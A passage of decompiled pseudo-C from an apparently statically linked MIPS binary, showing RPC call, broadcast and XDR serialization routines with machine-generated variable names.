  undefined1 auStack_2310 [12];
  undefined1 auStack_2304 [24];
  short *local_22ec;
  short *local_22e8;
  short *local_22e4;
  short *local_22e0;
  short *local_22dc;
  short *local_22d8;
  short *local_22d4;
  short *local_22d0;
  undefined1 auStack_22cc [12];
  undefined4 local_22c0;
  int local_22bc;
  undefined4 local_22b8;
  undefined4 local_22b0;
  undefined4 local_22ac;
  short *local_229c;
  int local_2298;
  undefined1 **local_2294;
  undefined4 local_2290;
  undefined1 *local_228c;
  uint local_2288;
  uint local_2284;
  int local_38;
  int local_34;
  int local_30;
  int local_2c;
  undefined1 *puVar14;
  undefined1 *puVar15;
  undefined1 *puVar16;
  undefined1 *puVar17;
  undefined1 *puVar18;
  undefined1 *puVar19;
  
  puVar20 = auStack_2360;
  puVar8 = (undefined4 *)param_1[2];
  local_30 = puVar8[7] * 1000 + (int)puVar8[8] / 1000;
  if (puVar8[10] != -1) {
    param_7 = puVar8[9];
    param_8 = puVar8[10];
  }
  local_2c = 0;
  local_34 = 2;
  local_38 = 0;
  iVar12 = 0;
  local_res4 = param_2;
  local_res8 = param_3;
  local_resc = param_4;
LAB_00418014:
  puVar11 = puVar8 + 0xe;
  if (local_res8 == (code *)0x0) goto LAB_00418140;
  puVar8[0xe] = 0;
  (**(code **)(puVar8[0xf] + 0x14))(puVar11,puVar8[0x14]);
  *(int *)puVar8[0x16] = *(int *)puVar8[0x16] + 1;
  iVar2 = (**(code **)(puVar8[0xf] + 4))(puVar11,&local_res4);
  if (((iVar2 == 0) ||
      (iVar2 = (**(code **)(*(int *)(*param_1 + 0x20) + 4))(*param_1,puVar11), iVar2 == 0)) ||
     (iVar2 = (*local_res8)(puVar11,local_resc), iVar2 == 0)) {
    uVar6 = 1;
    uVar3 = 1;
LAB_004180d0:
    puVar8[0xb] = uVar3;
    return uVar6;
  }
  local_2c = (**(code **)(puVar8[0xf] + 0x10))(puVar11);
LAB_004180fc:
  uVar3 = *puVar8;
  uVar6 = puVar8[0x16];
  *(undefined4 **)(puVar20 + 0x10) = puVar8 + 2;
  *(undefined4 *)(puVar20 + 0x14) = puVar8[6];
  iVar2 = (*(code *)PTR_FUN_00468be0)(uVar3,uVar6,local_2c,0);
  if (iVar2 != local_2c) {
    piVar5 = (int *)(*(code *)PTR_FUN_00468e48)();
    iVar2 = *piVar5;
    uVar6 = 3;
    uVar3 = 3;
LAB_00417fec:
    puVar8[0xb] = uVar3;
LAB_00417ff0:
    puVar8[0xc] = iVar2;
    return uVar6;
  }
  if ((param_7 == 0) && (param_8 == 0)) goto LAB_004182f8;
LAB_00418140:
  local_22b8 = *(undefined4 *)(PTR_DAT_00468e28 + 8);
  local_22c0 = *(undefined4 *)PTR_DAT_00468e28;
  local_22bc = *(int *)(PTR_DAT_00468e28 + 4);
  local_22b0 = param_6;
  local_22ac = param_5;
  local_233c = *puVar8;
  local_2338 = 1;
LAB_00418180:
  while (iVar2 = (*(code *)PTR_FUN_00468be4)(&local_233c,1,local_30), iVar2 == -1) {
    piVar5 = (int *)(*(code *)PTR_FUN_00468e48)();
    iVar2 = *piVar5;
    if (iVar2 != 4) {
      puVar8[0xb] = 4;
      puVar8[0xc] = iVar2;
      return 4;
    }
  }
  if (iVar2 != 0) {
    if ((local_2336 & 8) != 0) {
      iVar2 = -(local_2c + 0x10eU & 0xfffffff8);
      puVar13 = puVar20 + iVar2;
      puVar14 = puVar20 + iVar2;
      puVar15 = puVar20 + iVar2;
      puVar16 = puVar20 + iVar2;
      puVar17 = puVar20 + iVar2;
      puVar18 = puVar20 + iVar2;
      puVar19 = puVar20 + iVar2;
      local_229c = &local_2314;
      local_2294 = &local_2334;
      local_228c = puVar20 + iVar2 + 0x18;
      local_2290 = 1;
      puVar10 = puVar20 + iVar2 + 0x118;
      local_2330 = local_2c;
      local_2288 = 0x100;
      local_2298 = 0x10;
      local_2284 = 0;
      local_2334 = puVar10;
      iVar4 = (*(code *)PTR_FUN_00468be8)(*puVar8,&local_229c,0x2000);
      puVar20 = puVar20 + iVar2;
      if ((((-1 < iVar4) &&
           (iVar2 = (*(code *)PTR_FUN_00469280)(puVar10,puVar8[0x16],iVar4), puVar20 = puVar13,
           iVar2 == 0)) && (puVar20 = puVar14, (local_2284 & 0x2000) != 0)) &&
         (((local_2298 == 0 && (0xb < iVar4)) ||
          ((puVar20 = puVar15, local_2298 == 0x10 &&
           (((puVar20 = puVar16, local_2314 == 2 &&
             (iVar2 = (*(code *)PTR_FUN_00469280)(auStack_2310,puVar8 + 3,4), puVar20 = puVar17,
             iVar2 == 0)) && (puVar20 = puVar18, local_2312 == *(short *)((int)puVar8 + 10)))))))))
      {
        puVar10 = local_228c;
        if (local_2288 < 0xc) {
          puVar10 = (undefined1 *)0x0;
        }
        for (; puVar20 = puVar19, puVar10 != (undefined1 *)0x0;
            puVar10 = (undefined1 *)(*(code *)PTR_FUN_00468ddc)(&local_229c,puVar10)) {
          if ((*(int *)(puVar10 + 4) == 0) && (uVar3 = 4, *(int *)(puVar10 + 8) == 0xb)) {
            iVar2 = *(int *)(puVar10 + 0xc);
            uVar6 = 4;
            goto LAB_00417fec;
          }
        }
      }
    }
    do {
      local_2340 = 0x10;
      uVar6 = puVar8[0x17];
      uVar3 = *puVar8;
      *(undefined1 **)(puVar20 + 0x10) = auStack_2324;
      *(undefined4 **)(puVar20 + 0x14) = &local_2340;
      iVar2 = (*(code *)PTR_FUN_00468bec)(uVar3,puVar8 + 0x18,uVar6,0);
      if (-1 < iVar2) {
        if ((iVar2 < 4) || ((local_res8 != (code *)0x0 && (puVar8[0x18] != *(int *)puVar8[0x16]))))
        goto LAB_00418180;
        (*(code *)PTR_FUN_004693a0)(auStack_2304,puVar8 + 0x18,iVar2,1);
        iVar2 = (*(code *)PTR_FUN_00469184)(auStack_2304,auStack_22cc);
        if (iVar2 == 0) {
          puVar8[0xb] = 2;
        }
        else {
          (*(code *)PTR_FUN_0046926c)(auStack_22cc,puVar8 + 0xb);
          if (puVar8[0xb] == 0) {
            iVar12 = (**(code **)(*(int *)(*param_1 + 0x20) + 8))(*param_1,&local_22c0);
            if (iVar12 == 0) {
              puVar8[0xb] = 7;
              puVar8[0xc] = 6;
            }
            puVar1 = PTR_FUN_004690bc;
            if (local_22bc != 0) {
              *puVar11 = 2;
              (*(code *)puVar1)(puVar11,&local_22c0);
            }
          }
          else if ((0 < local_34) &&
                  (iVar2 = (**(code **)(*(int *)(*param_1 + 0x20) + 0xc))(), iVar2 != 0)) {
            local_34 = local_34 + -1;
            goto LAB_00418014;
          }
        }
        return puVar8[0xb];
      }
      piVar5 = (int *)(*(code *)PTR_FUN_00468e48)();
    } while (*piVar5 == 4);
    piVar5 = (int *)(*(code *)PTR_FUN_00468e48)();
    iVar2 = *piVar5;
    uVar6 = 4;
    if (iVar2 != 0xb) {
      puVar8[0xb] = 4;
      goto LAB_00417ff0;
    }
    goto LAB_00418180;
  }
  uVar3 = *puVar8;
  local_232c = 0x2260;
  local_2328 = &local_229c;
  iVar2 = (*(code *)PTR_FUN_004690b4)(uVar3,0x8912,&local_232c);
  if (iVar2 == 0) goto code_r0x004181e0;
LAB_00418280:
  uVar6 = 4;
  uVar3 = 4;
  goto LAB_004180d0;
code_r0x004181e0:
  uVar9 = local_232c >> 5;
  ppsVar7 = local_2328;
  while( true ) {
    if ((int)uVar9 < 1) goto LAB_00418280;
    local_22ec = *ppsVar7;
    local_22e8 = ppsVar7[1];
    local_22e4 = ppsVar7[2];
    local_22e0 = ppsVar7[3];
    local_22dc = ppsVar7[4];
    local_22d8 = ppsVar7[5];
    local_22d4 = ppsVar7[6];
    local_22d0 = ppsVar7[7];
    iVar2 = (*(code *)PTR_FUN_004690b4)(uVar3,0x8913,&local_22ec);
    uVar9 = uVar9 - 1;
    if (iVar2 < 0) goto LAB_00418280;
    if ((((uint)local_22dc & 0x10000) != 0) && (*(short *)(ppsVar7 + 4) == 2)) break;
    ppsVar7 = ppsVar7 + 8;
  }
  iVar12 = iVar12 + puVar8[7];
  for (local_38 = local_38 + puVar8[8]; 999999 < local_38; local_38 = local_38 + -1000000) {
    iVar12 = iVar12 + 1;
  }
  if ((param_7 <= iVar12) && ((iVar12 != param_7 || (param_8 <= local_38)))) {
LAB_004182f8:
    uVar6 = 5;
    uVar3 = 5;
    goto LAB_004180d0;
  }
  goto LAB_004180fc;
}

// ---- FUN_004186f0 @ 004186f0 ----

undefined4 FUN_004186f0(void)

{
  undefined *puVar1;
  undefined *puVar2;
  undefined4 local_30;
  uint local_2c;
  uint local_28;
  undefined1 auStack_24 [20];
  
  puVar1 = PTR_00468b48;
  (*(code *)PTR_FUN_00468fdc)(auStack_24,PTR_FUN_00469164,PTR_00468b48 + -0x2400);
  puVar2 = PTR_00468b48;
  (*(code *)PTR_FUN_0046934c)(puVar1 + -0x2400);
  if (*(int *)(puVar2 + -0x23e8) == 0) {
    (*(code *)PTR_FUN_00468bf0)(&local_2c,0);
    (*(code *)PTR_FUN_00468da0)(local_2c ^ local_28,PTR_00468b48 + -0x23e0);
    *(undefined4 *)(puVar2 + -0x23e8) = 1;
  }
  (*(code *)PTR_FUN_00469180)(PTR_00468b48 + -0x23e0,&local_30);
  (*(code *)PTR_FUN_00469214)(auStack_24,1);
  return local_30;
}

// ---- FUN_004187e0 @ 004187e0 ----

short FUN_004187e0(int param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined *puVar1;
  undefined *puVar2;
  int iVar3;
  undefined4 *puVar4;
  int iVar5;
  undefined4 uVar6;
  short local_38 [2];
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  undefined4 local_28;
  undefined4 local_24;
  
  puVar2 = PTR_FUN_00468bdc;
  puVar1 = PTR_LAB_00468b50;
  uVar6 = *(undefined4 *)(PTR_LAB_00468b50 + 0x28c4);
  local_34 = 0xffffffff;
  *(undefined2 *)(param_1 + 2) = 0x6f;
  local_38[0] = 0;
  iVar3 = (*(code *)puVar2)(param_1,100000,2,*(undefined4 *)(puVar1 + 0x28c0),uVar6,&local_34,400,
                            400);
  if (iVar3 != 0) {
    puVar4 = (undefined4 *)(*(code *)PTR_FUN_00468bd0)();
    local_24 = 0;
    local_30 = param_2;
    local_2c = param_3;
    local_28 = param_4;
    iVar5 = (*(code *)**(undefined4 **)(iVar3 + 4))
                      (iVar3,3,PTR_FUN_004692fc,&local_30,PTR_LAB_00468f6c,local_38,
                       *(undefined4 *)(PTR_LAB_00468b50 + 0x28c8),
                       *(undefined4 *)(PTR_LAB_00468b50 + 0x28cc));
    if (iVar5 == 0) {
      if (local_38[0] == 0) {
        *puVar4 = 0xf;
      }
    }
    else {
      *puVar4 = 0xe;
      (**(code **)(*(int *)(iVar3 + 4) + 8))(iVar3,puVar4 + 1);
    }
    (**(code **)(*(int *)(iVar3 + 4) + 0x10))(iVar3);
  }
  *(undefined2 *)(param_1 + 2) = 0;
  return local_38[0];
}

// ---- FUN_00418980 @ 00418980 ----

undefined4 FUN_00418980(undefined4 param_1,int param_2)

{
  int iVar1;
  undefined4 uVar2;
  
  iVar1 = (*(code *)PTR_FUN_00468e70)();
  if (iVar1 != 0) {
    iVar1 = (*(code *)PTR_FUN_00468e70)(param_1,param_2 + 4);
    if (iVar1 != 0) {
      iVar1 = (*(code *)PTR_FUN_00468e70)(param_1,param_2 + 8);
      if (iVar1 != 0) {
        uVar2 = (*(code *)PTR_FUN_00468e70)(param_1,param_2 + 0xc);
        return uVar2;
      }
    }
  }
  return 0;
}

// ---- FUN_00418a30 @ 00418a30 ----

void FUN_00418a30(int param_1,int *param_2)

{
  uint uVar1;
  int iVar2;
  
  if (*(int *)(param_1 + 8) == 0) {
    uVar1 = *(uint *)(param_1 + 0x18);
    if (uVar1 == 0) {
      *param_2 = 0;
      return;
    }
    if (uVar1 < 6) {
      (*(code *)(&_gp_1 + *(int *)(PTR_LAB_00468b50 + uVar1 * 4 + 0x28d0)))();
      return;
    }
    *param_2 = 0x10;
    param_2[2] = uVar1;
    param_2[1] = 0;
  }
  else if (*(int *)(param_1 + 8) == 1) {
    iVar2 = *(int *)(param_1 + 0xc);
    if (iVar2 == 1) {
      *param_2 = 7;
    }
    else if (iVar2 == 6) {
      *param_2 = 6;
    }
    else {
      *param_2 = 0x10;
      param_2[1] = 1;
      param_2[2] = iVar2;
    }
  }
  else {
    *param_2 = 0x10;
    param_2[1] = *(int *)(param_1 + 8);
  }
  iVar2 = *param_2;
  if (iVar2 == 7) {
    param_2[1] = *(int *)(param_1 + 0x10);
    return;
  }
  if (iVar2 == 9) {
    param_2[1] = *(int *)(param_1 + 0x1c);
    param_2[2] = *(int *)(param_1 + 0x20);
  }
  else if (iVar2 == 6) {
    param_2[1] = *(int *)(param_1 + 0x10);
    param_2[2] = *(int *)(param_1 + 0x14);
    return;
  }
  return;
}

// ---- FUN_00418b90 @ 00418b90 ----

undefined4 FUN_00418b90(int *param_1,int param_2)

{
  int iVar1;
  undefined4 uVar2;
  
  *(undefined4 *)(param_2 + 8) = 2;
  *(undefined4 *)(param_2 + 4) = 0;
  if (*param_1 == 0) {
    iVar1 = (*(code *)PTR_FUN_00468e70)();
    if (iVar1 != 0) {
      iVar1 = (*(code *)PTR_thunk_FUN_00419f5c_00468efc)(param_1,param_2 + 4);
      if (iVar1 != 0) {
        iVar1 = (*(code *)PTR_FUN_00468e70)(param_1,param_2 + 8);
        if (iVar1 != 0) {
          iVar1 = (*(code *)PTR_FUN_00468e70)(param_1,param_2 + 0xc);
          if (iVar1 != 0) {
            uVar2 = (*(code *)PTR_FUN_00468e70)(param_1,param_2 + 0x10);
            return uVar2;
          }
        }
      }
    }
  }
  return 0;
}

// ---- FUN_00418c6c @ 00418c6c ----

undefined4 FUN_00418c6c(undefined4 param_1,int *param_2)

{
  int iVar1;
  undefined4 uVar2;
  int *piVar3;
  code *UNRECOVERED_JUMPTABLE;
  
  iVar1 = (*(code *)PTR_thunk_FUN_00419f5c_00468efc)();
  if (iVar1 != 0) {
    piVar3 = param_2 + 1;
    if (*param_2 == 0) {
      iVar1 = (*(code *)PTR_FUN_00468e70)(param_1,piVar3);
      piVar3 = param_2 + 2;
      UNRECOVERED_JUMPTABLE = (code *)PTR_FUN_00468e70;
      if (iVar1 != 0) goto LAB_00418cf4;
    }
    else {
      UNRECOVERED_JUMPTABLE = (code *)PTR_thunk_FUN_00419f5c_00468efc;
      if (*param_2 == 1) {
LAB_00418cf4:
        uVar2 = (*UNRECOVERED_JUMPTABLE)(param_1,piVar3);
        return uVar2;
      }
    }
  }
  return 0;
}

// ---- FUN_00418d20 @ 00418d20 ----

undefined4 FUN_00418d20(undefined4 param_1,int param_2)

{
  int iVar1;
  undefined4 uVar2;
  
  iVar1 = (*(code *)PTR_FUN_00468e70)();
  if ((iVar1 != 0) &&
     (iVar1 = (*(code *)PTR_thunk_FUN_00419f5c_00468efc)(param_1,param_2 + 4), iVar1 != 0)) {
    if (*(int *)(param_2 + 4) == 1) {
      uVar2 = (*(code *)PTR_FUN_00468fbc)(param_1,param_2 + 8,param_2 + 0xc,PTR_00468b4c + 0x40e8,0)
      ;
      return uVar2;
    }
  }
  return 0;
}

// ---- FUN_00418dc4 @ 00418dc4 ----

void FUN_00418dc4(undefined4 param_1,undefined4 param_2)

{
  (*(code *)PTR_FUN_00468f24)(param_1,param_2,8);
  return;
}

// ---- FUN_00418de0 @ 00418de0 ----

void FUN_00418de0(undefined4 param_1,int param_2)

{
  int iVar1;
  
  iVar1 = (*(code *)PTR_thunk_FUN_00419f5c_00468efc)();
  if (iVar1 != 0) {
    (*(code *)PTR_FUN_00468d64)(param_1,param_2 + 4,param_2 + 8,400);
    return;
  }
  return;
}

// ---- FUN_00418e54 @ 00418e54 ----

undefined4 FUN_00418e54(undefined4 param_1,int param_2)

{
  int iVar1;
  undefined4 uVar2;
  
  iVar1 = (*(code *)PTR_FUN_004690bc)();
  if (iVar1 != 0) {
    iVar1 = (*(code *)PTR_thunk_FUN_00419f5c_00468efc)(param_1,param_2 + 0xc);
    if (iVar1 == 0) {
      return 0;
    }
    if (*(int *)(param_2 + 0xc) == 0) {
      uVar2 = (**(code **)(param_2 + 0x14))(param_1,*(undefined4 *)(param_2 + 0x10));
      return uVar2;
    }
    if (*(int *)(param_2 + 0xc) != 2) {
      return 1;
    }
    iVar1 = (*(code *)PTR_FUN_00468e70)(param_1,param_2 + 0x10);
    if (iVar1 != 0) {
      uVar2 = (*(code *)PTR_FUN_00468e70)(param_1,param_2 + 0x14);
      return uVar2;
    }
  }
  return 0;
}

// ---- FUN_00418f40 @ 00418f40 ----

void FUN_00418f40(int param_1,undefined4 param_2,undefined4 param_3)

{
  undefined1 auStack_38 [4];
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  undefined4 local_28;
  undefined4 local_24;
  undefined4 local_20;
  undefined4 local_1c;
  undefined4 local_18;
  
  local_2c = *(undefined4 *)(param_1 + 0x20);
  local_28 = *(undefined4 *)(param_1 + 0x24);
  local_24 = *(undefined4 *)(param_1 + 0x28);
  local_34 = 1;
  local_30 = 0;
  local_20 = 0;
  local_1c = param_3;
  local_18 = param_2;
  (**(code **)(*(int *)(param_1 + 8) + 0xc))(param_1,auStack_38);
  return;
}

// ---- FUN_00418fa4 @ 00418fa4 ----

void FUN_00418fa4(int param_1)

{
  undefined1 auStack_38 [4];
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  undefined4 local_28;
  undefined4 local_24;
  undefined4 local_20;
  
  local_28 = *(undefined4 *)(param_1 + 0x24);
  local_2c = *(undefined4 *)(param_1 + 0x20);
  local_24 = *(undefined4 *)(param_1 + 0x28);
  local_34 = 1;
  local_20 = 3;
  local_30 = 0;
  (**(code **)(*(int *)(param_1 + 8) + 0xc))(param_1,auStack_38);
  return;
}

// ---- FUN_00419004 @ 00419004 ----

void FUN_00419004(int param_1)

{
  undefined1 auStack_38 [4];
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  undefined4 local_28;
  undefined4 local_24;
  undefined4 local_20;
  
  local_28 = *(undefined4 *)(param_1 + 0x24);
  local_2c = *(undefined4 *)(param_1 + 0x20);
  local_24 = *(undefined4 *)(param_1 + 0x28);
  local_34 = 1;
  local_20 = 4;
  local_30 = 0;
  (**(code **)(*(int *)(param_1 + 8) + 0xc))(param_1,auStack_38);
  return;
}

// ---- FUN_00419064 @ 00419064 ----

void FUN_00419064(int param_1)

{
  undefined1 auStack_38 [4];
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  undefined4 local_28;
  undefined4 local_24;
  undefined4 local_20;
  
  local_28 = *(undefined4 *)(param_1 + 0x24);
  local_2c = *(undefined4 *)(param_1 + 0x20);
  local_24 = *(undefined4 *)(param_1 + 0x28);
  local_34 = 1;
  local_20 = 5;
  local_30 = 0;
  (**(code **)(*(int *)(param_1 + 8) + 0xc))(param_1,auStack_38);
  return;
}

// ---- FUN_004190c4 @ 004190c4 ----

void FUN_004190c4(int param_1,undefined4 param_2)

{
  undefined1 auStack_38 [4];
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  undefined4 local_28;
  
  local_2c = 1;
  local_34 = 1;
  local_30 = 1;
  local_28 = param_2;
  (**(code **)(*(int *)(param_1 + 8) + 0xc))(param_1,auStack_38);
  return;
}

// ---- FUN_00419110 @ 00419110 ----

void FUN_00419110(undefined4 param_1)

{
  (*(code *)PTR_FUN_00468bf4)(param_1,5);
  return;
}

// ---- FUN_0041912c @ 0041912c ----

void FUN_0041912c(int param_1)

{
  undefined1 auStack_38 [4];
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  undefined4 local_28;
  undefined4 local_24;
  undefined4 local_20;
  
  local_28 = *(undefined4 *)(param_1 + 0x24);
  local_2c = *(undefined4 *)(param_1 + 0x20);
  local_24 = *(undefined4 *)(param_1 + 0x28);
  local_20 = 1;
  local_34 = 1;
  local_30 = 0;
  (**(code **)(*(int *)(param_1 + 8) + 0xc))(param_1,auStack_38);
  return;
}

// ---- FUN_00419188 @ 00419188 ----

void FUN_00419188(int param_1,undefined4 param_2,undefined4 param_3)

{
  undefined1 auStack_38 [4];
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  undefined4 local_28;
  undefined4 local_24;
  undefined4 local_20;
  undefined4 local_1c;
  undefined4 local_18;
  
  local_2c = *(undefined4 *)(param_1 + 0x20);
  local_28 = *(undefined4 *)(param_1 + 0x24);
  local_24 = *(undefined4 *)(param_1 + 0x28);
  local_34 = 1;
  local_20 = 2;
  local_30 = 0;
  local_1c = param_2;
  local_18 = param_3;
  (**(code **)(*(int *)(param_1 + 8) + 0xc))(param_1,auStack_38);
  return;
}

// ---- FUN_004191f0 @ 004191f0 ----

undefined4 * FUN_004191f0(int param_1,int param_2,undefined4 *param_3)

{
  undefined4 *puVar1;
  int iVar2;
  undefined4 *puVar3;
  undefined4 *puVar4;
  
  iVar2 = (*(code *)PTR_FUN_00468bb8)();
  puVar1 = *(undefined4 **)(iVar2 + 0xb8);
  puVar4 = (undefined4 *)0x0;
  while ((puVar3 = puVar1, puVar3 != (undefined4 *)0x0 &&
         ((puVar3[1] != param_1 || (puVar3[2] != param_2))))) {
    puVar4 = puVar3;
    puVar1 = (undefined4 *)*puVar3;
  }
  *param_3 = puVar4;
  return puVar3;
}

// ---- FUN_0041928c @ 0041928c ----

void FUN_0041928c(int param_1)

{
  bool bVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  undefined4 *puVar5;
  uint uVar6;
  uint uVar7;
  int iVar8;
  int local_510;
  uint local_50c;
  undefined4 local_508;
  int local_504;
  undefined1 *local_500;
  undefined4 local_4fc;
  undefined1 *local_4f8;
  int local_4f4;
  undefined1 auStack_4f0 [12];
  int local_4e4;
  uint local_4e0;
  undefined4 local_4dc;
  int local_4d8;
  undefined1 *local_4d4;
  undefined4 local_4d0;
  undefined1 *local_4c8;
  undefined1 auStack_4c0 [400];
  undefined1 auStack_330 [400];
  undefined1 auStack_1a0 [400];
  
  local_4d4 = auStack_4c0;
  local_4c8 = auStack_330;
  iVar2 = (*(code *)PTR_FUN_00468bb8)();
  iVar8 = *(int *)(param_1 * 4 + *(int *)(iVar2 + 0xb4));
  if (iVar8 != 0) {
    do {
      iVar3 = (*(code *)**(undefined4 **)(iVar8 + 8))(iVar8,auStack_4f0);
      if (iVar3 != 0) {
        local_510 = local_4e4;
        local_50c = local_4e0;
        local_504 = local_4d8;
        local_508 = local_4dc;
        local_500 = local_4d4;
        local_4fc = local_4d0;
        local_4f8 = auStack_1a0;
        local_4f4 = iVar8;
        if (local_4d8 == 0) {
          *(undefined4 *)(iVar8 + 0x20) = *(undefined4 *)PTR_DAT_00468e28;
          *(undefined4 *)(iVar8 + 0x28) = 0;
        }
        else {
          iVar3 = (*(code *)PTR_FUN_00468dac)(&local_510,auStack_4f0);
          if (iVar3 != 0) {
            (*(code *)PTR_FUN_00468bf4)(iVar8,iVar3);
            goto LAB_0041945c;
          }
        }
        uVar6 = 0xffffffff;
        bVar1 = false;
        uVar7 = 0;
        for (puVar5 = *(undefined4 **)(iVar2 + 0xb8); puVar5 != (undefined4 *)0x0;
            puVar5 = (undefined4 *)*puVar5) {
          uVar4 = uVar7;
          if (puVar5[1] == local_510) {
            uVar4 = puVar5[2];
            bVar1 = true;
            if (uVar4 == local_50c) {
              (*(code *)puVar5[3])(&local_510,iVar8);
              goto LAB_0041945c;
            }
            if (uVar4 < uVar6) {
              uVar6 = uVar4;
            }
            if (uVar4 <= uVar7) {
              bVar1 = true;
              uVar4 = uVar7;
            }
          }
          uVar7 = uVar4;
        }
        if (bVar1) {
          (*(code *)PTR_FUN_00468bf8)(iVar8);
        }
        else {
          (*(code *)PTR_FUN_00468bfc)(iVar8);
        }
      }
LAB_0041945c:
      iVar3 = (**(code **)(*(int *)(iVar8 + 8) + 4))(iVar8);
      if (iVar3 == 0) {
        (**(code **)(*(int *)(iVar8 + 8) + 0x14))(iVar8);
        return;
      }
    } while (iVar3 == 1);
  }
  return;
}

// ---- FUN_004194c8 @ 004194c8 ----

void FUN_004194c8(uint *param_1)

{
  int iVar1;
  int iVar2;
  uint uVar3;
  int iVar4;
  
  iVar1 = (*(code *)PTR_FUN_00468d58)();
  for (iVar4 = 0; iVar4 < iVar1; iVar4 = iVar4 + 0x20) {
    uVar3 = *param_1;
    while( true ) {
      iVar2 = (*(code *)PTR_FUN_00468f14)(uVar3);
      if (iVar2 == 0) break;
      (*(code *)PTR_FUN_00468c00)(iVar4 + iVar2 + -1);
      uVar3 = uVar3 ^ 1 << (iVar2 - 1U & 0x1f);
    }
    param_1 = param_1 + 1;
  }
  return;
}

// ---- FUN_00419598 @ 00419598 ----

void FUN_00419598(undefined4 param_1)

{
  bool bVar1;
  uint uVar2;
  undefined4 *puVar3;
  undefined4 local_88 [32];
  
  uVar2 = 0;
  while( true ) {
    puVar3 = local_88 + uVar2;
    bVar1 = 0x1f < uVar2;
    uVar2 = uVar2 + 1;
    if (bVar1) break;
    *puVar3 = 0;
  }
  local_88[0] = param_1;
  (*(code *)PTR_FUN_00468c04)();
  return;
}

// ---- FUN_004195fc @ 004195fc ----

void FUN_004195fc(undefined4 param_1,undefined4 param_2)

{
  undefined *puVar1;
  undefined4 *puVar2;
  int iVar3;
  undefined4 uVar4;
  undefined4 *local_20 [2];
  
  puVar2 = (undefined4 *)(*(code *)(PTR_LAB_00468b50 + -0x6e10))(param_1,param_2,local_20);
  if (puVar2 != (undefined4 *)0x0) {
    uVar4 = *puVar2;
    if (local_20[0] == (undefined4 *)0x0) {
      iVar3 = (*(code *)PTR_FUN_00468bb8)();
      *(undefined4 *)(iVar3 + 0xb8) = uVar4;
    }
    else {
      *local_20[0] = uVar4;
    }
    puVar1 = PTR_FUN_00468d34;
    *puVar2 = 0;
    (*(code *)puVar1)(puVar2);
    (*(code *)PTR_FUN_00469254)(param_1,param_2);
  }
  return;
}

// ---- FUN_004196bc @ 004196bc ----

void FUN_004196bc(void)

{
  int iVar1;
  
  while( true ) {
    iVar1 = (*(code *)PTR_FUN_00468bb8)();
    iVar1 = *(int *)(iVar1 + 0xb8);
    if (iVar1 == 0) break;
    (*(code *)PTR_FUN_00468c08)(*(undefined4 *)(iVar1 + 4),*(undefined4 *)(iVar1 + 8));
  }
  return;
}

// ---- FUN_0041972c @ 0041972c ----

undefined4 FUN_0041972c(int param_1,undefined4 param_2,undefined4 param_3,int param_4,int param_5)

{
  undefined *puVar1;
  int iVar2;
  undefined4 *puVar3;
  undefined4 uVar4;
  undefined1 auStack_28 [8];
  
  iVar2 = (*(code *)(PTR_LAB_00468b50 + -0x6e10))(param_2,param_3,auStack_28);
  if (iVar2 == 0) {
    puVar3 = (undefined4 *)(*(code *)PTR_FUN_00469260)(0x10);
    puVar1 = PTR_FUN_00468bb8;
    if (puVar3 == (undefined4 *)0x0) {
      return 0;
    }
    puVar3[3] = param_4;
    puVar3[1] = param_2;
    puVar3[2] = param_3;
    iVar2 = (*(code *)puVar1)();
    *puVar3 = *(undefined4 *)(iVar2 + 0xb8);
    *(undefined4 **)(iVar2 + 0xb8) = puVar3;
  }
  else if (*(int *)(iVar2 + 0xc) != param_4) {
    return 0;
  }
  uVar4 = 1;
  if (param_5 != 0) {
    uVar4 = (*(code *)PTR_FUN_00468ec0)(param_2,param_3,param_5,*(undefined2 *)(param_1 + 4));
  }
  return uVar4;
}

// ---- FUN_00419848 @ 00419848 ----

void FUN_00419848(uint *param_1)

{
  int iVar1;
  int *piVar2;
  uint *puVar3;
  uint uVar4;
  
  uVar4 = *param_1;
  iVar1 = (*(code *)PTR_FUN_00468d58)();
  if ((int)uVar4 < iVar1) {
    iVar1 = (*(code *)PTR_FUN_00468bb8)();
    piVar2 = (int *)(*(int *)(iVar1 + 0xb4) + uVar4 * 4);
    if ((uint *)*piVar2 == param_1) {
      *piVar2 = 0;
      if ((int)uVar4 < 0x400) {
        iVar1 = (*(code *)PTR_FUN_00468c0c)();
        puVar3 = (uint *)((uVar4 >> 5) * 4 + iVar1);
        *puVar3 = *puVar3 & ~(1 << (uVar4 & 0x1f));
      }
      iVar1 = 0;
      while( true ) {
        piVar2 = (int *)(*(code *)PTR_FUN_00468c10)();
        if (*piVar2 <= iVar1) break;
        piVar2 = (int *)(*(code *)PTR_FUN_00468c14)();
        puVar3 = (uint *)(iVar1 * 8 + *piVar2);
        iVar1 = iVar1 + 1;
        if (*puVar3 == uVar4) {
          *puVar3 = 0xffffffff;
        }
      }
    }
  }
  return;
}

// ---- FUN_00419964 @ 00419964 ----

void FUN_00419964(int param_1,int param_2)

{
  ushort uVar1;
  int iVar2;
  int *piVar3;
  int *piVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  code *pcVar8;
  
  iVar6 = 0;
  iVar7 = 0;
  while( true ) {
    piVar3 = (int *)(*(code *)PTR_FUN_00468c10)();
    piVar4 = (int *)(param_1 + iVar6 * 8);
    if ((*piVar3 <= iVar6) || (param_2 <= iVar7)) break;
    iVar5 = *piVar4;
    if ((iVar5 != -1) && (uVar1 = *(ushort *)((int)piVar4 + 6), uVar1 != 0)) {
      iVar7 = iVar7 + 1;
      pcVar8 = (code *)PTR_FUN_00468c00;
      if ((uVar1 & 0x20) != 0) {
        iVar2 = (*(code *)PTR_FUN_00468bb8)(iVar5);
        iVar5 = *(int *)(iVar5 * 4 + *(int *)(iVar2 + 0xb4));
        pcVar8 = (code *)PTR_FUN_00468c18;
      }
      (*pcVar8)(iVar5);
    }
    iVar6 = iVar6 + 1;
  }
  return;
}

// ---- FUN_00419a68 @ 00419a68 ----

void FUN_00419a68(uint *param_1)

{
  undefined *puVar1;
  int iVar2;
  int iVar3;
  int *piVar4;
  int *piVar5;
